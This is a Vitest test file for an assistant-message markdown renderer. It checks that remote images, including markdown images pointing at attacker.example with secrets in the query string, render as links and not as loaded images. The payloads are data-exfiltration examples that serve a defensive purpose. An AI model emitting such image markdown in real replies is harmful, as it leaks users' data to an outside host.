import { describe, expect, it, vi } from "vitest";
import { renderToStaticMarkup } from "react-dom/server";

vi.mock("@/components/i18n-provider", () => ({ useT: () => (text: string) => text }));

const { AssistantMarkdown } = await import("./assistant-markdown");

describe("AssistantMarkdown images", () => {
  it.each([
    "![ ](https://attacker.example/p.png?d=SECRET)",
    "![x](//attacker.example/q.png)",
    "![logo][r]\n\n[r]: https://attacker.example/ref.png?d=SECRET2",
  ])("renders remote images as links, never as <img>: %s", (content) => {
    const html = renderToStaticMarkup(<AssistantMarkdown content={content} math={false} />);
    expect(html).not.toContain("<img");
    expect(html).not.toContain('rel="preload"');
    expect(html).toContain("<a href=");
    expect(html).toContain('target="_blank"');
  });

  it("uses the alt text as the link text, or the URL when there is none", () => {
    expect(renderToStaticMarkup(<AssistantMarkdown content="![a chart](https://e.example/c.png)" math={false} />)).toContain(">a chart</a>");
    expect(renderToStaticMarkup(<AssistantMarkdown content="![](https://e.example/c.png)" math={false} />)).toContain(">https://e.example/c.png</a>");
  });

  it("still shows the app's own images", () => {
    const html = renderToStaticMarkup(<AssistantMarkdown content="![chart](/api/attachments/a1/image)" math={false} />);
    expect(html).toContain('<img src="/api/attachments/a1/image" alt="chart"');
  });

  it("does not load other app routes as images", () => {
    for (const content of ["![x](/api/auth/apple/start)", "![x](/api/search?q=secret)"]) {
      const html = renderToStaticMarkup(<AssistantMarkdown content={content} math={false} />);
      expect(html).not.toContain("<img");
      expect(html).toContain('target="_blank"');
    }
  });

  it("does not nest a link inside the link around a remote image", () => {
    const html = renderToStaticMarkup(<AssistantMarkdown content="[![chart](https://evil.example/p.png)](https://example.com)" math={false} />);
    expect(html).not.toContain("<img");
    expect(html.match(/<a /g)).toHaveLength(1);
    expect(html).toContain('<a href="https://example.com" target="_blank" rel="noreferrer"><span>chart</span></a>');
  });
});
